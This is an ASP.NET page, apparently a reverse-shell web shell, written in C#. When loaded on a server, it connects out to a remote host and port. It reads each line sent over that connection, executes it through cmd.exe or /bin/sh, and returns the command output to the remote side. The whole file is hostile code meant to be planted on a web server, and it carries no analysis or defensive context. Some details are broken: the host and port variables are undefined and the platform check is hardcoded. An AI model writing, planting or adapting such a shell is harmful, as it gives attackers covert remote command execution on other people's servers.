<%@ Page Language="C#" %>
<%
using (TcpClient sock = new TcpClient()) {
  sock.Connect(host, port);
  NetworkStream st = sock.GetStream();
  string line = "";
  while (true) {
    int b = st.ReadByte();
    if (b < 0) break;
    if (b == 10) {
      var psi = new System.Diagnostics.ProcessStartInfo();
      bool win = true;
      psi.FileName = win ? "cmd.exe" : "/bin/sh";
      psi.Arguments = (win ? "/c " : "-c ") + line;
      psi.UseShellExecute = false;
      psi.RedirectStandardOutput = true;
      psi.CreateNoWindow = true;
      using (var p = System.Diagnostics.Process.Start(psi)) {
        string so = p.StandardOutput.ReadToEnd();
        p.WaitForExit(120000);
        st.Write(System.Text.Encoding.UTF8.GetBytes(so), 0, so.Length);
      }
      line = "";
      Response.Write("ok");
    } else {
      line += (char)b;
    }
  }
}
%>
